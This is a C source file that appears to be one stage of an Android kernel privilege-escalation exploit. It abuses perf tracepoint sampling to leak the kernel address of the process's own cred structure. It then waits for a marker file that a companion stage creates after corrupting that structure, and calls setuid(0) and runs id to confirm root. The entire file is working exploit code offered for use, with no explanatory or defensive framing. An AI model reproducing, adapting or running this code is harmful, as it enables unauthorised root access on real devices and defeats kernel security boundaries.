/* credhold: leak our own fresh cred (setuid(getuid()) -> prepare_creds),
 * keep the process alive so the cred stays allocated, wait for a marker
 * file, then call setuid(0) and exec id.  The marker is only created after
 * the UAR destructor fake has written to cred+8; if that write did not
 * land, setuid(0) fails with EPERM and this prints the failure honestly.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <unistd.h>

#ifndef PERF_EVENT_IOC_ENABLE
#define PERF_EVENT_IOC_ENABLE _IO('$', 0)
#define PERF_EVENT_IOC_DISABLE _IO('$', 1)
#define PERF_EVENT_IOC_RESET _IO('$', 3)
#endif

#ifndef __NR_perf_event_open
#define __NR_perf_event_open 241
#endif

static long perf_open(struct perf_event_attr *a, pid_t pid, int cpu,
		      int group, unsigned long flags)
{
	return syscall(__NR_perf_event_open, a, pid, cpu, group, flags);
}

static uint32_t rd32(const void *p)
{
	uint32_t v;
	memcpy(&v, p, 4);
	return v;
}

static uint64_t rd64(const void *p)
{
	uint64_t v;
	memcpy(&v, p, 8);
	return v;
}

static int scan_one(unsigned int id, uint64_t *cred_ptr, uint64_t *cred_site)
{
	const int page = 4096;
	const int data_pages = 8;
	struct perf_event_attr attr;
	struct perf_event_mmap_page *meta;
	unsigned char *ring, *data;
	uint64_t head, tail;
	uint32_t mask;
	long fd;
	int found = 0;

	memset(&attr, 0, sizeof(attr));
	attr.type = PERF_TYPE_TRACEPOINT;
	attr.size = sizeof(attr);
	attr.config = id;
	attr.sample_period = 1;
	attr.sample_type = PERF_SAMPLE_RAW;
	attr.disabled = 1;
	attr.wakeup_events = 1;
	attr.exclude_hv = 1;
	fd = perf_open(&attr, 0, -1, -1, 0);
	if (fd < 0)
		return -errno;
	ring = mmap(NULL, (size_t)(data_pages + 1) * page,
		    PROT_READ | PROT_WRITE, MAP_SHARED, (int)fd, 0);
	if (ring == MAP_FAILED) {
		int e = errno;
		close((int)fd);
		return -e;
	}
	meta = (struct perf_event_mmap_page *)ring;
	ioctl((int)fd, PERF_EVENT_IOC_RESET, 0);
	ioctl((int)fd, PERF_EVENT_IOC_ENABLE, 0);
	/* Three identical calls: at least one cred_jar alloc each time.
	 * The last matching event is the cred installed by the last call.
	 */
	syscall(SYS_setuid, (uid_t)syscall(SYS_getuid));
	syscall(SYS_setuid, (uid_t)syscall(SYS_getuid));
	syscall(SYS_setuid, (uid_t)syscall(SYS_getuid));
	ioctl((int)fd, PERF_EVENT_IOC_DISABLE, 0);
	__sync_synchronize();
	head = meta->data_head;
	tail = meta->data_tail;
	mask = (uint32_t)meta->data_size - 1;
	data = ring + meta->data_offset;
	while (tail < head) {
		struct perf_event_header hdr;
		uint32_t off = (uint32_t)tail & mask;
		unsigned int i;

		for (i = 0; i < sizeof(hdr); i++)
			((unsigned char *)&hdr)[i] = data[(off + i) & mask];
		if (hdr.size < sizeof(hdr) || hdr.size > page) {
			tail += 8;
			continue;
		}
		if (hdr.type == PERF_RECORD_SAMPLE && hdr.size >= 12) {
			unsigned char rec[1024];
			uint32_t raw_size;

			if (hdr.size <= sizeof(rec)) {
				for (i = 0; i < hdr.size; i++)
					rec[i] = data[(off + i) & mask];
				raw_size = rd32(rec + 8);
				if (raw_size >= 44 && 12 + raw_size <= hdr.size) {
					const unsigned char *raw = rec + 12;
					uint64_t req = rd64(raw + 24);
					uint64_t alloc = rd64(raw + 32);
					if (req == 0xa8ULL && alloc == 0xc0ULL) {
						*cred_ptr = rd64(raw + 16);
						*cred_site = rd64(raw + 8);
						found = 1;
					}
				}
			}
		}
		tail += hdr.size;
	}
	meta->data_tail = head;
	munmap(ring, (size_t)(data_pages + 1) * page);
	close((int)fd);
	return found;
}

int main(int argc, char **argv)
{
	unsigned int id = 219;
	const char *marker = "/data/local/tmp/cred_go";
	uint64_t ptr = 0, site = 0;
	int i, r;

	if (argc > 1)
		id = (unsigned int)strtoul(argv[1], NULL, 0);
	if (argc > 2)
		marker = argv[2];
	setvbuf(stdout, NULL, _IONBF, 0);
	printf("credhold pid=%d uid=%d euid=%d id=%u marker=%s\n",
	       (int)getpid(), (int)getuid(), (int)geteuid(), id, marker);
	unlink(marker);
	r = scan_one(id, &ptr, &site);
	if (r != 1) {
		printf("LEAK_FAIL r=%d\n", r);
		return 1;
	}
	printf("CRED=0x%llx site=0x%llx pid=%d\n",
	       (unsigned long long)ptr, (unsigned long long)site, (int)getpid());
	printf("WAITING marker=%s timeout=300s\n", marker);
	for (i = 0; i < 3000; i++) {
		if (access(marker, F_OK) == 0) {
			long rc;
			int e;

			unlink(marker);
			printf("MARKER seen uid=%d euid=%d\n",
			       (int)getuid(), (int)geteuid());
			errno = 0;
			rc = syscall(SYS_setuid, 0);
			e = errno;
			printf("SETUID0 rc=%ld errno=%d uid=%d euid=%d gid=%d egid=%d\n",
			       rc, e, (int)getuid(), (int)geteuid(),
			       (int)getgid(), (int)getegid());
			if (rc != 0) {
				printf("ROOT_FAIL\n");
				return 3;
			}
			printf("ROOT_OK\n");
			execl("/system/bin/id", "id", NULL);
			perror("execl id");
			return 4;
		}
		usleep(100000);
	}
	printf("TIMEOUT uid=%d euid=%d\n", (int)getuid(), (int)geteuid());
	return 2;
}
